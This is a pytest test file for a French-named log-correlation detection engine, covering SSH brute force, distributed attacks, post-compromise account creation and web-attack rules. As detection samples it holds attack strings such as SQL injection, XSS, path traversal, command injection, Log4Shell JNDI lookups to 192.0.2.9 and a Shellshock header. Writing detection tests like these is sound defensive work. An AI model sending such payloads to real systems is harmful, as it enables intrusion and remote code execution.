import pytest

from sentinelle.moteur import Moteur
from sentinelle.sigma import charger

from .outils import ATTAQUANT, AUTRE, alertes, echec, noms, requete, succes, syslog


def rafale(n, pas=10, debut=0, **options):
    return [e for k in range(n) for e in echec(debut + k * pas, **options)]


def test_seuil_exact():
    assert "ssh_force_brute" not in noms(rafale(9))
    assert "ssh_force_brute" in noms(rafale(10))


def test_fenetre_exacte():
    # 10 échecs : 300 secondes entre le premier et le dernier passent, 306 non.
    assert "ssh_force_brute" in noms(rafale(9, 30), echec(300))
    assert "ssh_force_brute" not in noms(rafale(10, 34))


def test_les_adresses_ne_se_melangent_pas():
    assert "ssh_force_brute" not in noms(rafale(9), rafale(9, ip=AUTRE))


def test_une_seule_alerte_qui_se_complete():
    trouvees = [a for a in alertes(rafale(50)) if a.regle.nom == "ssh_force_brute"]
    assert len(trouvees) == 1
    assert trouvees[0].nombre == 50
    assert trouvees[0].fin - trouvees[0].debut == 490


def test_deux_vagues_font_deux_alertes():
    trouvees = alertes(rafale(12), rafale(12, debut=9000))
    assert [a.nombre for a in trouvees if a.regle.nom == "ssh_force_brute"] == [12, 12]


def test_essai_de_comptes():
    comptes = [e for k in range(6) for e in echec(k * 60, user=f"compte{k}")]
    assert "ssh_utilisateurs_multiples" in noms(comptes)
    assert "ssh_utilisateurs_multiples" not in noms(rafale(9, user="root"))


def test_serveur_sans_mot_de_passe():
    """Avec les clés seules, sshd n'écrit jamais « Failed password »."""
    lignes = [
        e
        for k in range(6)
        for e in syslog(f"Invalid user compte{k} from {ATTAQUANT} port 9", k * 20)
    ]
    assert "ssh_utilisateurs_multiples" in noms(lignes)


def test_attaque_distribuee():
    lignes = [e for k in range(8) for e in echec(k * 300, ip=f"192.0.2.{k}")]
    (a,) = alertes(lignes)
    assert (a.regle.nom, a.cle) == ("ssh_attaque_distribuee", "root sur srv")
    assert len(a.adresses) == 8
    ailleurs = [e for k in range(7) for e in echec(k * 300, ip=f"192.0.2.{k}")]
    assert not alertes(ailleurs)


def test_compromission():
    (critique,) = [a for a in alertes(rafale(12), succes(130)) if a.regle.niveau == "critical"]
    assert critique.regle.nom == "ssh_compromission"
    assert critique.cle == ATTAQUANT
    assert "Accepted password" in critique.preuves[-1].brut


@pytest.mark.parametrize(
    "suite",
    [
        [rafale(12), succes(130, ip=AUTRE)],  # quelqu'un d'autre se connecte
        [rafale(12), succes(9000)],  # bien plus tard
        [rafale(12), succes(130, methode="publickey")],  # une clé ne se devine pas
        [succes(0), rafale(12, debut=10)],  # connecté avant, pas après
        [rafale(3), succes(40)],  # une personne qui se trompe
    ],
)
def test_ce_qui_n_est_pas_une_compromission(suite):
    assert "ssh_compromission" not in noms(*suite)


def test_compte_cree_apres_intrusion():
    cree = syslog("new user: name=eve, UID=1002, GID=1002", 400, "useradd")
    ailleurs = syslog("new user: name=eve, UID=1002, GID=1002", 400, "useradd", hote="autre")
    assert "compromission_puis_compte" in noms(rafale(12), succes(130), cree)
    assert "compromission_puis_compte" not in noms(rafale(12), succes(130), ailleurs)
    assert noms(cree) == {"compte_cree"}
    assert not noms(syslog("new user: name=redis, UID=112, GID=120", 0, "useradd"))


def test_meme_adresse_sur_ssh_et_web():
    assert "attaque_ssh_et_web" in noms(requete("/.env", code=404), rafale(10, debut=60))
    assert "attaque_ssh_et_web" not in noms(
        requete("/.env", code=404, ip=AUTRE), rafale(10, debut=60)
    )


def test_pages_cachees_et_image_absente():
    differentes = [e for k in range(20) for e in requete(f"/{k}", k, 404)]
    meme = [e for k in range(200) for e in requete("/logo.png", k / 2, 404)]
    assert "web_decouverte" in noms(differentes)
    assert not noms(meme)


def test_fichier_sensible_servi_ou_non():
    assert noms(requete("/.env", code=404)) == {"web_fichier_sensible"}
    assert "web_fichier_sensible_servi" in noms(requete("/.env", code=200))


@pytest.mark.parametrize(
    ("cible", "regle"),
    [
        ("/p?id=1'%20OR%20'1'='1", "web_injection_sql"),
        ("/p?id=1%20AND%20SLEEP(5)", "web_injection_sql"),
        ("/p?id=1%2527%2520union%2520select%25201", "web_injection_sql"),
        ("/p?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "web_xss"),
        ("/p?f=..%2f..%2f..%2fetc%2fpasswd", "web_traversee"),
        ("/p?h=;cat%20/etc/hostname", "web_commande"),
        ("/p?q=$%7Bjndi:ldap://192.0.2.9/a%7D", "web_commande"),
        ("/uploads/x.php", "web_porte_derobee"),
    ],
)
def test_attaques_web(cible, regle):
    assert regle in noms(requete(cible))


def test_attaques_cachees_dans_le_navigateur_annonce():
    assert "web_commande" in noms(requete("/", agent="${${lower:j}ndi:ldap://192.0.2.9/a}"))
    assert "web_commande" in noms(requete("/", agent="() { :; }; /bin/bash -c id"))
    assert "web_outil_attaque" in noms(requete("/", agent="sqlmap/1.8"))


@pytest.mark.parametrize(
    "cible",
    [
        "/recherche?q=l%27or+et+l%27argent",
        "/recherche?q=coffret+d%27or+%3D+cadeau",
        "/recherche?q=select+hotel+from+paris",
        "/blog/union-select-committee",
        "/blog/le-script-de-theatre",
        "/recherche?q=rock%27n%27roll+and+blues",
        "/recherche?q=1+or+2+personnes",
        "/environnement",
        "/images/photo.jpg",
        "/retour?url=/compte/adresse",
        "/recherche?q=chat+%26+chien",
    ],
)
def test_visites_normales(cible):
    assert not noms(requete(cible))


def test_vol_de_compte_web():
    refus = [e for k in range(12) for e in requete("/login", k * 5, 401, "POST")]
    assert "web_compte_vole" in noms(refus, requete("/login", 70, 302, "POST"))
    assert "web_compte_vole" not in noms(refus[:4], requete("/login", 70, 302, "POST"))


def test_la_memoire_ne_suit_pas_la_taille_de_l_attaque():
    moteur = Moteur(charger())
    for k in range(45_000):
        for e in echec(k * 2, user=f"u{k}", ip=f"10.{k >> 16}.{k >> 8 & 255}.{k & 255}"):
            moteur.traiter(e)
    # Quatre corrélations suivent chaque adresse ou compte ; seules celles sur 24 heures durent.
    durables = sum(1 for nom, _ in moteur.suivis if nom != "ssh_insistance")
    assert durables < 45_000
    for k in range(5_000):
        for e in echec(90_000 + k, user=f"v{k}"):
            moteur.traiter(e)
    for (nom, groupe), suivi in moteur.suivis.items():
        if groupe == (ATTAQUANT,):
            assert len(suivi.recents or suivi.valeurs or ()) <= 10, nom
